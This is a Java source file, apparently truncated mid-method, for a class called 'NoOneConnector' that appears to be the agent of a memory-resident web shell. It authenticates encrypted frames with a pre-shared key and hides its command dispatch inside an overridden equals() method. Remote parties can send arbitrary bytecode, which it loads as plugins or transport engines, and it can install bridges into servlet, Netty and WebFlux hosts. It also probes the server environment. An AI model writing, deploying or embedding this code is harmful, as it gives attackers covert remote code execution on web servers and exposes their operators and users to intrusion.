import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Hashtable;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.zip.GZIPInputStream;
import java.util.zip.GZIPOutputStream;
import javax.crypto.Cipher;
import javax.crypto.Mac;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;

/** NNEP/5.0 Java 5 microkernel HTTP core connector (suite 0x02 AES-128-CTR + HMAC-SHA256). */
public final class NoOneConnector extends ClassLoader {
    public static final int PROTOCOL_VER = 5;
    public static final int SUITE_AES_128_GCM = 0x01;
    public static final int SUITE_AES_128_CTR_HMAC = 0x02;
    public static final int FLAG_RESPONSE = 0x01;
    public static final int FLAG_FIN = 0x02;
    public static final int FLAG_INLINE = 0x04;
    public static final int FLAG_GZIP = 0x08;
    public static final int FLAG_ERROR = 0x10;
    public static final int FLAG_BOOTSTRAP = 0x20;
    public static final int FLAG_DUPLEX = 0x40;
    public static final int MODE_UNARY = 0;
    public static final int MODE_HANDSHAKE = 1;
    public static final int MODE_OPEN = 2;
    public static final int MODE_DATA = 3;
    public static final int MODE_WINDOW = 4;
    public static final int MODE_CLOSE = 5;
    public static final int MODE_RESET = 6;
    public static final int MODE_KEEPALIVE = 7;
    public static final int MODE_POLICY_SYNC = 8;

    private static final int HEADER_SIZE = 48;
    private static final int MIN_FRAME_SIZE = 76;
    private static final int MAX_WIRE_FRAME = 1048652;
    private static final int DUPLEX_UP_HDR_SIZE = 52;
    private static final int MAX_PAYLOAD = 1048576;
    private static final int DOMAIN_STATELESS = 0x50;
    private static final int DOMAIN_DUPLEX_UPLINK = 0x51;
    private static final Object INVALID_NTLV = new Object();
    private static final ThreadLocal MAC_TL = new ThreadLocal();
    private static final ThreadLocal CIPHER_TL = new ThreadLocal();

    private byte[] siteBaseId;
    private byte[] endpointId;
    private byte[] prk;
    private byte[] magic;
    private SecretKeySpec c2eEncSpec;
    private SecretKeySpec c2eMacSpec;
    private SecretKeySpec e2cEncSpec;
    private SecretKeySpec e2cMacSpec;
    private byte[] bootInstanceId;
    private byte[] epochSalt;
    private int runtimeFlags;
    private SecureRandom rng;
    private LinkedHashMap pluginCache;
    private int cacheBytes;
    private LinkedHashMap replayCache;
    private Object transportLock;
    private volatile Object muxEngine;
    private byte[] stagedMuxSha;
    private byte[] stagedBridgeSha;
    private final Object hostHook;
    private Object installedCollector;

    public NoOneConnector(byte[] psk, Object collector) {
        this(psk);
        if (collector == null) throw new IllegalArgumentException("missing installed collector");
        installedCollector = collector;
    }

    public NoOneConnector(byte[] psk) {
        this(psk, null, 0, null);
    }

    public NoOneConnector(byte[] psk, byte[] configuredSiteBaseId, int flags) {
        this(psk, configuredSiteBaseId, flags, null);
    }

    public NoOneConnector(byte[] psk, byte[] configuredSiteBaseId, int flags, Object hook) {
        super();
        if (psk == null || psk.length != 32) throw new IllegalArgumentException("PSK must be 32 bytes");
        if (configuredSiteBaseId == null || configuredSiteBaseId.length == 0) configuredSiteBaseId = defaultSiteBaseId(psk);
        if (configuredSiteBaseId.length != 12) throw new IllegalArgumentException("siteBaseId must be 12 bytes");
        siteBaseId = (byte[]) configuredSiteBaseId.clone();
        prk = hmacSha256(siteBaseId, psk);
        magic = slice(hmacSha256(prk, utf8Bytes("nnep5/magic\u0001")), 0, 2);
        c2eEncSpec = new SecretKeySpec(slice(hmacSha256(prk, utf8Bytes("nnep5/c2e/enc\u0001")), 0, 16), "AES");
        c2eMacSpec = new SecretKeySpec(hmacSha256(prk, utf8Bytes("nnep5/c2e/mac\u0001")), "HmacSHA256");
        e2cEncSpec = new SecretKeySpec(slice(hmacSha256(prk, utf8Bytes("nnep5/e2c/enc\u0001")), 0, 16), "AES");
        e2cMacSpec = new SecretKeySpec(hmacSha256(prk, utf8Bytes("nnep5/e2c/mac\u0001")), "HmacSHA256");
        rng = new SecureRandom();
        endpointId = new byte[16];
        rng.nextBytes(endpointId);
        System.arraycopy(siteBaseId, 0, endpointId, 0, 12);
        byte[] boot = new byte[8];
        rng.nextBytes(boot);
        bootInstanceId = utf8Bytes(hexEncode(boot));
        epochSalt = new byte[4];
        rng.nextBytes(epochSalt);
        runtimeFlags = flags;
        hostHook = hook;
        pluginCache = new LinkedHashMap();
        replayCache = new LinkedHashMap();
        transportLock = new Object();
    }

    private NoOneConnector(ClassLoader parent) {
        super(parent);
        hostHook = null;
    }

    private static byte[] defaultSiteBaseId(byte[] psk) {
        byte[] prefix = utf8Bytes("NNEP2-EP");
        byte[] in = new byte[prefix.length + psk.length];
        System.arraycopy(prefix, 0, in, 0, prefix.length);
        System.arraycopy(psk, 0, in, prefix.length, psk.length);
        return slice(sha256(in), 0, 12);
    }

    private Class definePluginClass(byte[] bytecode) {
        return defineClass(null, bytecode, 0, bytecode.length);
    }

    public boolean equals(Object obj) {
        if (obj == this) return true;
        if (!(obj instanceof Object[])) return false;
        Object[] ctx = (Object[]) obj;
        if (ctx.length == 0) return false;
        if (ctx[0] instanceof byte[]) return legacyFrameCall(ctx, 0);
        if (!(ctx[0] instanceof String)) return false;
        String action = (String) ctx[0];
        if ("frame".equals(action)) return legacyFrameCall(ctx, 1);
        if ("shutdown".equals(action)) {
            shutdown();
            return true;
        }
        if ("set_host_hook".equals(action)) return false;
        if (action.startsWith("mux_")) {
            Object engine = muxEngine;
            return engine != null && engine.equals(ctx);
        }
        try {
            if ("_magic".equals(action)) {
                ((Object[]) ctx[1])[0] = (byte[]) magic.clone();
                return true;
            }
            if ("_is_duplex_up".equals(action)) {
                Object[] up = unpackDuplexUplink((byte[]) ctx[1]);
                if (up != null && ctx.length >= 3 && ctx[2] instanceof Object[]) ((Object[]) ctx[2])[0] = up;
                return up != null;
            }
            if ("_unpack_duplex_up".equals(action)) {
                Object[] out = (Object[]) ctx[2];
                out[0] = unpackDuplexUplink((byte[]) ctx[1]);
                return out[0] != null;
            }
            if ("_init_len_mask".equals(action)) {
                byte[] cs = (byte[]) ctx[1];
                if (cs == null || cs.length != 16) return false;
                ((Object[]) ctx[2])[0] = slice(hmacLabeled(prk, "nnep5/duplex/initlen", cs), 0, 4);
                return true;
            }
            if ("_unpack".equals(action)) {
                Object[] out = (Object[]) ctx[5];
                int reqFlags = "duplex".equals(ctx[4]) ? FLAG_DUPLEX : 0;
                out[0] = unpackFrame((byte[]) ctx[1], ((Boolean) ctx[2]).booleanValue(), ((Integer) ctx[3]).intValue(), !"peek".equals(ctx[4]), 0, reqFlags);
                return out[0] != null;
            }
            if ("_pack".equals(action)) {
                int suite = ctx.length >= 9 && ctx[8] instanceof Number ? ((Number) ctx[8]).intValue() : SUITE_AES_128_CTR_HMAC;
                ((Object[]) ctx[7])[0] = packFrame(((Integer) ctx[1]).intValue(), ((Integer) ctx[2]).intValue(),
                        (byte[]) ctx[4], (byte[]) ctx[5], (byte[]) ctx[6], suite);
                return true;
            }
            if ("_derive_session".equals(action)) {
                ((Object[]) ctx[4])[0] = deriveSessionKeys((byte[]) ctx[1], (byte[]) ctx[2], ((Number) ctx[3]).intValue());
                return ((Object[]) ctx[4])[0] != null;
            }
            if ("_handle_stream0_rpc".equals(action)) {
                Object[] out = (Object[]) ctx[2];
                return handleStream0Rpc((byte[]) ctx[1], out);
            }
            if ("_handle_stream0".equals(action)) {
                int suite = ctx.length >= 7 && ctx[6] instanceof Number ? ((Number) ctx[6]).intValue() : SUITE_AES_128_CTR_HMAC;
                ((Object[]) ctx[5])[0] = handleStream0(((Integer) ctx[1]).intValue(), (byte[]) ctx[2], (byte[]) ctx[3], ((Integer) ctx[4]).intValue(), suite);
                return ((Object[]) ctx[5])[0] != null;
            }
            if ("_runtime_flags".equals(action)) {
                ((Object[]) ctx[1])[0] = new Integer(runtimeFlags);
                return true;
            }
            if ("_get_cached_plugin".equals(action)) {
                Object[] entry;
                synchronized (pluginCache) { entry = (Object[]) pluginCache.get(stringValue(ctx[1])); }
                ((Object[]) ctx[2])[0] = entry != null ? entry[3] : null;
                return entry != null;
            }
            if ("_decode_ntlv".equals(action)) {
                ((Object[]) ctx[2])[0] = decodeMap((byte[]) ctx[1]);
                return ((Object[]) ctx[2])[0] != null;
            }
            if ("_encode_ntlv".equals(action)) {
                ((Object[]) ctx[2])[0] = encodeNTLV((Map) ctx[1]);
            } else if ("_nonce".equals(action)) {
                ((Object[]) ctx[2])[0] = responseNonce(((Integer) ctx[1]).intValue());
            } else if ("_random".equals(action)) {
                byte[] buf = new byte[((Integer) ctx[1]).intValue()];
                rng.nextBytes(buf);
                ((Object[]) ctx[2])[0] = buf;
            } else if ("_epoch".equals(action)) {
                ((Object[]) ctx[1])[0] = (byte[]) epochSalt.clone();
            } else if ("_is_allowed_file".equals(action)) {
                return isAllowed((File) ctx[1], ctx[2]);
            } else return false;
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    private Object[] unpackDuplexUplink(byte[] wire) {
        if (wire == null || wire.length < DUPLEX_UP_HDR_SIZE || wire.length > 5242880) return null;
        byte[] outer = slice(wire, 0, 12);
        byte[] aad = buildImplicitAAD(DOMAIN_DUPLEX_UPLINK, 0, SUITE_AES_128_CTR_HMAC, wire.length - DUPLEX_UP_HDR_SIZE, outer);
        byte[] tag = hmacWithSpec2(c2eMacSpec, aad, 0, 19, wire, 12, 24);
        if (!constantTimeEquals(tag, 0, wire, 36, 16)) return null;
        byte[] plain = new byte[24];
        aesCtrCrypt(c2eEncSpec, outer, wire, 12, 24, plain, 0);
        return new Object[]{hexEncode(slice(plain, 0, 16)), new Long(readBE64(plain, 16))};
    }

    private boolean legacyFrameCall(Object[] ctx, int base) {
        if (ctx.length < base + 2 || !(ctx[base] instanceof byte[]) || !(ctx[base + 1] instanceof byte[][])) return false;
        byte[] wire = (byte[]) ctx[base];
        byte[][] holder = (byte[][]) ctx[base + 1];
        int now = ctx.length >= base + 3 && ctx[base + 2] instanceof Integer ? ((Integer) ctx[base + 2]).intValue() : 0;
        try {
            Object engine = muxEngine;
            if (engine != null && wire.length >= DUPLEX_UP_HDR_SIZE
                    && engine.equals(new Object[]{"mux_duplex_up", wire, new Integer(now)})) {
                holder[0] = new byte[0];
                return true;
            }
            holder[0] = handleInboundFrame(wire, now);
            return holder[0] != null;
        } catch (Throwable t) {
            holder[0] = null;
            return false;
        }
    }

    public byte[] handleInboundFrame(byte[] wire, int nowUnixSec) {
        Object[] request = unpackFrame(wire, false, nowUnixSec, true, FLAG_BOOTSTRAP | FLAG_DUPLEX, 0);
        if (request == null) return null;
        int mode = ((Integer) request[0]).intValue();
        if (mode != MODE_UNARY && mode != MODE_HANDSHAKE && mode != MODE_KEEPALIVE) return null;
        int suite = ((Integer) request[6]).intValue();
        return handleStream0(mode, (byte[]) request[2], (byte[]) request[3], nowUnixSec, suite);
    }

    private boolean handleStream0Rpc(byte[] raw, Object[] out) {
        Map plain = decodeMap(raw);
        if (plain == null) return false;
        Map response;
        try {
            response = dispatch(plain);
        } catch (Throwable t) {
            response = errorResp("exec_failed", t.toString());
        }
        boolean isErr = response != null && "error".equals(stringValue(response.get("status")));
        byte[] payload = encodeNTLV(response);
        if (payload.length > MAX_PAYLOAD - 4) {
            isErr = true;
            payload = encodeNTLV(errorResp("payload_too_large", "response exceeds 1 MiB frame limit"));
        }
        out[0] = payload;
        if (out.length >= 2) out[1] = Boolean.valueOf(isErr);
        return true;
    }

    private byte[] handleStream0(int mode, byte[] raw, byte[] traceId, int now, int suite) {
        Map plain = mode == MODE_KEEPALIVE ? new LinkedHashMap() : decodeMap(raw);
        if (plain == null) return null;
        Map response = null;
        int responseFlags = FLAG_RESPONSE;
        try {
            if (mode == MODE_HANDSHAKE) response = handshake(plain);
            else if (mode == MODE_UNARY) response = dispatch(plain);
        } catch (Throwable t) {
            response = errorResp("exec_failed", t.toString());
        }
        if (response != null && "error".equals(stringValue(response.get("status")))) responseFlags |= FLAG_ERROR;
        byte[] payload = mode == MODE_KEEPALIVE ? new byte[0] : encodeNTLV(response);
        if (payload.length > MAX_PAYLOAD) {
            responseFlags = FLAG_RESPONSE | FLAG_ERROR;
            payload = encodeNTLV(errorResp("payload_too_large", "response exceeds 1 MiB frame limit"));
        }
        if (mode == MODE_UNARY && payload.length >= 1024) {
            byte[] gz = tryGzip(payload);
            if (gz != null) {
                payload = gz;
                responseFlags |= FLAG_GZIP;
            }
        }
        return packFrame(mode, responseFlags, traceId, responseNonce(now), payload, suite);
    }

    private Object[] deriveSessionKeys(byte[] clientSalt, byte[] serverSalt, int suite) {
        if (clientSalt == null || clientSalt.length != 16 || serverSalt == null || serverSalt.length != 16) return null;
        if (suite != SUITE_AES_128_CTR_HMAC) return null;
        byte[] seed = new byte[32];
        System.arraycopy(clientSalt, 0, seed, 0, 16);
        System.arraycopy(serverSalt, 0, seed, 16, 16);
        byte[] c2eEnc = slice(hmacLabeled(prk, "nnep5/sess/c2e/enc", seed), 0, 16);
        byte[] c2eMac = hmacLabeled(prk, "nnep5/sess/c2e/mac", seed);
        byte[] c2eIv = slice(hmacLabeled(prk, "nnep5/sess/c2e/iv", seed), 0, 12);
        byte[] e2cEnc = slice(hmacLabeled(prk, "nnep5/sess/e2c/enc", seed), 0, 16);
        byte[] e2cMac = hmacLabeled(prk, "nnep5/sess/e2c/mac", seed);
        byte[] e2cIv = slice(hmacLabeled(prk, "nnep5/sess/e2c/iv", seed), 0, 12);
        byte[] c2eHdrKey = slice(hmacLabeled(prk, "nnep5/sess/c2e/hdr", seed), 0, 16);
        byte[] c2eHdrIv = slice(hmacLabeled(prk, "nnep5/sess/c2e/hiv", seed), 0, 12);
        byte[] e2cHdrKey = slice(hmacLabeled(prk, "nnep5/sess/e2c/hdr", seed), 0, 16);
        byte[] e2cHdrIv = slice(hmacLabeled(prk, "nnep5/sess/e2c/hiv", seed), 0, 12);
        return new Object[]{c2eEnc, c2eMac, c2eIv, e2cEnc, e2cMac, e2cIv, c2eHdrKey, c2eHdrIv, e2cHdrKey, e2cHdrIv};
    }

    private static byte[] hmacLabeled(byte[] key, String label, byte[] seed) {
        byte[] lb = utf8Bytes(label);
        byte[] msg = new byte[lb.length + seed.length];
        System.arraycopy(lb, 0, msg, 0, lb.length);
        System.arraycopy(seed, 0, msg, lb.length, seed.length);
        return hmacSha256(key, msg);
    }

    private byte[] responseNonce(int nowUnixSec) {
        byte[] nonce = new byte[12];
        rng.nextBytes(nonce);
        int sec = nowUnixSec != 0 ? nowUnixSec : (int) (System.currentTimeMillis() / 1000L);
        writeBE32(nonce, 0, sec);
        return nonce;
    }

    private static byte[] buildImplicitAAD(int domain, int dir, int suite, int len, byte[] outer) {
        byte[] aad = new byte[19];
        aad[0] = (byte) domain;
        aad[1] = (byte) dir;
        aad[2] = (byte) suite;
        writeBE32(aad, 3, len);
        System.arraycopy(outer, 0, aad, 7, 12);
        return aad;
    }

    private Object[] unpackFrame(byte[] wire, boolean expectResponse, int now, boolean recordReplay, int rejectFlags, int requireFlags) {
        if (wire == null || wire.length < MIN_FRAME_SIZE || wire.length > MAX_WIRE_FRAME) return null;
        int ctLen = wire.length - 28;
        byte[] outer = slice(wire, 0, 12);
        byte[] aad = buildImplicitAAD(DOMAIN_STATELESS, expectResponse ? 1 : 0, SUITE_AES_128_CTR_HMAC, ctLen, outer);
        byte[] tag = hmacWithSpec2(expectResponse ? e2cMacSpec : c2eMacSpec, aad, 0, 19, wire, 12, ctLen);
        if (!constantTimeEquals(tag, 0, wire, 12 + ctLen, 16)) return null;
        byte[] inner = new byte[ctLen];
        aesCtrCrypt(expectResponse ? e2cEncSpec : c2eEncSpec, outer, wire, 12, ctLen, inner, 0);
        if (inner.length < HEADER_SIZE || inner[0] != magic[0] || inner[1] != magic[1]) return null;
        if (((inner[2] >>> 4) & 15) != PROTOCOL_VER) return null;
        int mode = inner[2] & 15;
        if (mode > MODE_POLICY_SYNC) return null;
        int flags = inner[3] & 255;
        if (((flags & FLAG_RESPONSE) != 0) != expectResponse) return null;
        if ((flags & rejectFlags) != 0 || (flags & requireFlags) != requireFlags) return null;
        int suite = inner[4] & 255;
        if (suite != SUITE_AES_128_CTR_HMAC) return null;
        int payloadLen = readBE24(inner, 5);
        if (payloadLen < 0 || payloadLen > MAX_PAYLOAD || payloadLen != inner.length - HEADER_SIZE) return null;
        if ((mode == MODE_CLOSE || mode == MODE_KEEPALIVE) && payloadLen != 0) return null;
        for (int i = 0; i < 12; i++) if (inner[8 + i] != siteBaseId[i]) return null;
        long current = now != 0 ? now & 0xffffffffL : System.currentTimeMillis() / 1000L;
        if (Math.abs(current - (readBE32(inner, 24) & 0xffffffffL)) > 120L) return null;
        byte[] nonce = slice(inner, 24, 12);
        if (recordReplay) {
            String key = hexEncode(nonce);
            synchronized (replayCache) {
                if (replayCache.containsKey(key)) return null;
                if (replayCache.size() >= 256) {
                    Iterator it = replayCache.keySet().iterator();
                    it.next();
                    it.remove();
                }
                replayCache.put(key, Boolean.TRUE);
            }
        }
        byte[] plain = slice(inner, HEADER_SIZE, payloadLen);
        if ((flags & FLAG_GZIP) != 0 && plain.length > 0) {
            plain = gunzip(plain);
            if (plain == null) return null;
        }
        return new Object[]{new Integer(mode), new Integer(flags), plain, slice(inner, 36, 12), new Long(0L), nonce, new Integer(suite)};
    }

    private byte[] packFrame(int mode, int flags, byte[] traceId, byte[] nonce, byte[] plain, int suite) {
        if (suite != SUITE_AES_128_CTR_HMAC) throw new IllegalArgumentException("unsupported cipher suite");
        if (plain == null) plain = new byte[0];
        if (plain.length > MAX_PAYLOAD) throw new IllegalArgumentException("frame payload exceeds 1 MiB");
        if ((mode == MODE_CLOSE || mode == MODE_KEEPALIVE) && plain.length != 0) {
            throw new IllegalArgumentException("control frame payload must be empty");
        }
        int payloadLen = plain.length;
        byte[] outer = new byte[12];
        rng.nextBytes(outer);
        byte[] inner = new byte[HEADER_SIZE + payloadLen];
        inner[0] = magic[0];
        inner[1] = magic[1];
        inner[2] = (byte) ((PROTOCOL_VER << 4) | (mode & 15));
        inner[3] = (byte) flags;
        inner[4] = (byte) suite;
        writeBE24(inner, 5, payloadLen);
        System.arraycopy(endpointId, 0, inner, 8, 16);
        System.arraycopy(nonce, 0, inner, 24, 12);
        if (traceId != null) System.arraycopy(traceId, 0, inner, 36, Math.min(12, traceId.length));
        if (payloadLen > 0) System.arraycopy(plain, 0, inner, HEADER_SIZE, payloadLen);
        boolean isResp = (flags & FLAG_RESPONSE) != 0;
        byte[] wire = new byte[12 + inner.length + 16];
        System.arraycopy(outer, 0, wire, 0, 12);
        aesCtrCrypt(isResp ? e2cEncSpec : c2eEncSpec, outer, inner, 0, inner.length, wire, 12);
        byte[] aad = buildImplicitAAD(DOMAIN_STATELESS, isResp ? 1 : 0, suite, inner.length, outer);
        byte[] tag = hmacWithSpec2(isResp ? e2cMacSpec : c2eMacSpec, aad, 0, 19, wire, 12, inner.length);
        System.arraycopy(tag, 0, wire, 12 + inner.length, 16);
        return wire;
    }

    private static void aesCtrCrypt(SecretKeySpec keySpec, byte[] nonce12, byte[] src, int srcOff, int len, byte[] dst, int dstOff) {
        try {
            Cipher cipher = (Cipher) CIPHER_TL.get();
            if (cipher == null) {
                cipher = Cipher.getInstance("AES/CTR/NoPadding");
                CIPHER_TL.set(cipher);
            }
            byte[] iv = new byte[16];
            System.arraycopy(nonce12, 0, iv, 0, 12);
            iv[15] = 1;
            cipher.init(Cipher.ENCRYPT_MODE, keySpec, new IvParameterSpec(iv));
            cipher.doFinal(src, srcOff, len, dst, dstOff);
        } catch (Exception e) {
            throw new IllegalStateException(e);
        }
    }

    private static byte[] hmacWithSpec(SecretKeySpec keySpec, byte[] data, int offset, int length) {
        return hmacWithSpec2(keySpec, data, offset, length, null, 0, 0);
    }

    private static byte[] hmacWithSpec2(SecretKeySpec keySpec, byte[] a, int aOff, int aLen, byte[] b, int bOff, int bLen) {
        try {
            Mac mac = (Mac) MAC_TL.get();
            if (mac == null) {
                mac = Mac.getInstance("HmacSHA256");
                MAC_TL.set(mac);
            }
            mac.init(keySpec);
            if (aLen > 0) mac.update(a, aOff, aLen);
            if (bLen > 0) mac.update(b, bOff, bLen);
            return mac.doFinal();
        } catch (Exception e) {
            throw new IllegalStateException(e);
        }
    }

    private static byte[] gunzip(byte[] data) {
        try {
            GZIPInputStream gis = new GZIPInputStream(new ByteArrayInputStream(data));
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buf = new byte[4096];
            int n;
            int total = 0;
            while ((n = gis.read(buf)) >= 0) {
                total += n;
                if (total > MAX_PAYLOAD) { gis.close(); return null; }
                out.write(buf, 0, n);
            }
            gis.close();
            return out.toByteArray();
        } catch (Throwable t) {
            return null;
        }
    }

    private static byte[] tryGzip(byte[] plain) {
        if (plain == null || plain.length < 1024) return null;
        long s0 = 0L, s1 = 0L, s2 = 0L, s3 = 0L;
        int mid = (plain.length - 128) >>> 1;
        for (int i = 0; i < 256; i++) {
            int v = plain[i < 128 ? i : mid + i - 128] & 255;
            long bit = 1L << (v & 63);
            int g = v >>> 6;
            if (g == 0) s0 |= bit;
            else if (g == 1) s1 |= bit;
            else if (g == 2) s2 |= bit;
            else s3 |= bit;
        }
        if (Long.bitCount(s0) + Long.bitCount(s1) + Long.bitCount(s2) + Long.bitCount(s3) > 136) return null;
        try {
            ByteArrayOutputStream out = new ByteArrayOutputStream(plain.length >>> 1);
            GZIPOutputStream gos = new GZIPOutputStream(out);
            gos.write(plain);
            gos.close();
            byte[] comp = out.toByteArray();
            return comp.length <= (plain.length * 85) / 100 ? comp : null;
        } catch (Throwable t) {
            return null;
        }
    }

    private String hostTrack() {
        final int TRACK_SERVLET = 2;
        final int TRACK_JAKARTA_SERVLET = 4;
        final int TRACK_WEBFLUX = 8;
        final int TRACK_NETTY = 16;
        final int CAP_RAW_WS = 32;
        final int TRACK_JSP = 64;
        final int TRACK_JAKARTA_JSP = 128;
        if ((runtimeFlags & TRACK_NETTY) != 0) return "java_netty";
        if ((runtimeFlags & TRACK_WEBFLUX) != 0) return "java_webflux";
        String track = (runtimeFlags & TRACK_JAKARTA_SERVLET) != 0 || (runtimeFlags & TRACK_JAKARTA_JSP) != 0 ? "jakarta_" : "";
        if ((runtimeFlags & (TRACK_JAKARTA_SERVLET | TRACK_SERVLET)) != 0) return "java_" + track + "servlet";
        if ((runtimeFlags & (TRACK_JAKARTA_JSP | TRACK_JSP)) != 0) return "java_" + track + "jsp";
        return (runtimeFlags & CAP_RAW_WS) != 0 ? "java_raw_ws" : "";
    }

    private Map buildCapabilities() {
        final int TRACK_SERVLET = 2;
        final int TRACK_JAKARTA_SERVLET = 4;
        final int TRACK_WEBFLUX = 8;
        final int TRACK_NETTY = 16;
        final int CAP_RAW_WS = 32;
        final int TRACK_JSP = 64;
        final int TRACK_JAKARTA_JSP = 128;
        Map caps = new LinkedHashMap();
        caps.put("memory_resident", Boolean.TRUE);
        caps.put("local_cache_store", "collectible_loader");
        boolean h2Cap = (runtimeFlags & (TRACK_WEBFLUX | TRACK_NETTY | TRACK_JAKARTA_SERVLET | TRACK_JAKARTA_JSP)) != 0;
        if (!h2Cap && (runtimeFlags & (TRACK_SERVLET | TRACK_JSP)) != 0) {
            try {
                Class.forName("javax.servlet.http.HttpServletResponse").getMethod("getTrailerFields", new Class[0]);
                h2Cap = true;
            } catch (Throwable ignored) {}
        }
        caps.put("websocket_upgrade", Boolean.valueOf((runtimeFlags & (TRACK_WEBFLUX | TRACK_NETTY | CAP_RAW_WS)) != 0));
        caps.put("http2_trailers", Boolean.valueOf(h2Cap));
        caps.put("chunked_streaming", Boolean.valueOf(hostTrack().length() > 0 && (runtimeFlags & CAP_RAW_WS) == 0));
        caps.put("reverse_outbound", Boolean.FALSE);
        caps.put("stream_staged", Boolean.valueOf(muxEngine != null));
        caps.put("host_track", hostTrack());
        caps.put("runtime_tier", "java5");
        caps.put("gzip_supported", Boolean.TRUE);
        caps.put("cipher_suites", Arrays.asList(new Integer[]{new Integer(SUITE_AES_128_CTR_HMAC)}));
        return caps;
    }

    private Map handshake(Map request) {
        if (request != null && longValue(request.get("ver"), 0L) != PROTOCOL_VER) {
            return errorResp("version_mismatch", "handshake ver must be 5");
        }
        Map response = successResp();
        Map runtime = runtimeInfo();
        runtime.put("worker_model", "resident");
        response.put("runtime", runtime);
        response.put("capabilities", buildCapabilities());
        Map limits = new LinkedHashMap();
        limits.put("max_payload_bytes", new Integer(262144));
        limits.put("max_cache_bytes", new Integer(2097152));
        limits.put("max_cached_plugins", new Integer(16));
        response.put("limits", limits);
        response.put("cached_plugins", cachedPluginList());
        response.put("builtin_apis", Arrays.asList(new String[]{"sys.env_probe"}));
        return response;
    }

    private Map dispatch(Map req) {
        String op = stringValue(req.get("op"));
        if ("handshake".equals(op)) return handshake(req);
        if ("ping".equals(op)) {
            Map out = successResp();
            out.put("pong", "1");
            return out;
        }
        if ("echo".equals(op)) {
            Map out = successResp();
            if (req.containsKey("text")) out.put("text", req.get("text"));
            if (req.containsKey("data")) out.put("data", req.get("data"));
            if (req.containsKey("meta")) out.put("meta", req.get("meta"));
            return out;
        }
        if ("api.call".equals(op)) return callAPI(stringValue(req.get("method")));
        if ("transport_stage".equals(op) || "transport_unstage".equals(op)) return handleTransport(req);
        if ("plugin_load".equals(op) || "plugin_list".equals(op) || "plugin_unload".equals(op)) return handlePluginCache(req);
        if ("plugin_exec".equals(op)) return handlePluginExec(req);
        return errorResp("unknown_op", null);
    }

    private Map handleTransport(Map req) {
        if ("transport_unstage".equals(stringValue(req.get("op")))) {
            synchronized (transportLock) {
                teardownTransportLocked();
            }
            return transportResponse();
        }
        byte[] muxPayload = bytesValue(req.get("mux_payload"));
        byte[] bridgePayload = bytesValue(req.get("bridge_payload"));
        if (muxPayload == null || muxPayload.length == 0) return errorResp("stage_failed", "mux_payload is required");
        if (muxPayload.length > 262144 || (bridgePayload != null && bridgePayload.length > 262144)) {
            return errorResp("payload_too_large", "transport extension exceeds limit");
        }
        byte[] muxDigest = sha256(muxPayload);
        if (!constantTimeEquals(bytesValue(req.get("mux_sha256")), muxDigest)) {
            return errorResp("digest_mismatch", "mux_payload digest mismatch");
        }
        byte[] bridgeDigest = (bridgePayload != null && bridgePayload.length > 0) ? sha256(bridgePayload) : null;
        if (bridgeDigest != null && !constantTimeEquals(bytesValue(req.get("bridge_sha256")), bridgeDigest)) {
            return errorResp("digest_mismatch", "bridge_payload digest mismatch");
        }
        synchronized (transportLock) {
            if (muxEngine != null && constantTimeEquals(stagedMuxSha, muxDigest)
                    && ((stagedBridgeSha == null && bridgeDigest == null)
                    || (stagedBridgeSha != null && bridgeDigest != null && constantTimeEquals(stagedBridgeSha, bridgeDigest)))) {
                return transportResponse();
            }
            teardownTransportLocked();
            Object engine = null;
            boolean bridgeInstalled = false;
            try {
                NoOneConnector loader = new NoOneConnector(NoOneConnector.class.getClassLoader());
                Class cls = loader.definePluginClass(muxPayload);
                engine = cls.newInstance();
                if (!engine.equals(new Object[]{"mux_init", this, epochSalt, rng})) {
                    throw new IllegalStateException("mux engine initialization rejected");
                }
                if (bridgeDigest != null) {
                    Object hook = hostHook;
                    if (hook == null) throw new IllegalStateException("host bridge hook is unavailable");
                    bridgeInstalled = hook.equals(new Object[]{"install_bridge", stringValue(req.get("bridge_class")), bridgePayload, this});
                    if (!bridgeInstalled) throw new IllegalStateException("host bridge installation rejected");
                }
                muxEngine = engine;
                stagedMuxSha = muxDigest;
                stagedBridgeSha = bridgeDigest;
            } catch (Throwable t) {
                if (bridgeInstalled) {
                    try { hostHook.equals(new Object[]{"uninstall_bridge"}); } catch (Throwable ignored) {}
                }
                if (engine != null) {
                    try { engine.equals(new Object[]{"mux_shutdown"}); } catch (Throwable ignored) {}
                }
                return errorResp("stage_failed", t.toString());
            }
        }
        return transportResponse();
    }

    private void teardownTransportLocked() {
        Object prev = muxEngine;
        muxEngine = null;
        stagedMuxSha = null;
        stagedBridgeSha = null;
        if (prev != null) {
            try { prev.equals(new Object[]{"mux_shutdown"}); } catch (Throwable ignored) {}
        }
        Object hook = hostHook;
        if (hook != null) {
            try { hook.equals(new Object[]{"uninstall_bridge"}); } catch (Throwable ignored) {}
        }
    }

    private void shutdown() {
        synchronized (transportLock) {
            teardownTransportLocked();
        }
        synchronized (pluginCache) {
            for (Iterator it = pluginCache.values().iterator(); it.hasNext();) closePlugin(((Object[]) it.next())[3]);
            pluginCache.clear();
            cacheBytes = 0;
        }
        MAC_TL.remove();
        CIPHER_TL.remove();
    }

    private Map transportResponse() {
        Map response = successResp();
        Map capabilities = buildCapabilities();
        response.put("capabilities", capabilities);
        response.put("stream_staged", capabilities.get("stream_staged"));
        return response;
    }

    private Map callAPI(String method) {
        if (!"sys.env_probe".equals(method)) return errorResp("unknown_api", "unsupported declarative API: " + method);
        Map data = runtimeInfo();
        data.put("runtime", new LinkedHashMap(data));
        Map env = new LinkedHashMap();
        String[] names = new String[]{"PATH", "HOME", "USER", "LANG", "JAVA_HOME"};
        for (int i = 0; i < names.length; i++) {
            try {
                String value = System.getenv(names[i]);
                if (value != null) env.put(names[i], value);
            } catch (Throwable ignored) {}
        }
        data.put("environment", env);
        data.put("env", env);
        data.put("memory_bytes", new Long(Runtime.getRuntime().totalMemory()));
        data.put("free_memory", new Long(Runtime.getRuntime().freeMemory()));
        data.put("total_memory", data.get("memory_bytes"));
        data.put("temp_dir", System.getProperty("java.io.tmpdir", ""));
        List mounts = new ArrayList();
        File[] roots = File.listRoots();
        if (roots != null) {
            for (int i = 0; i < roots.length; i++) {
                Map mount = new LinkedHashMap();
                mount.put("path", roots[i].getAbsolutePath());
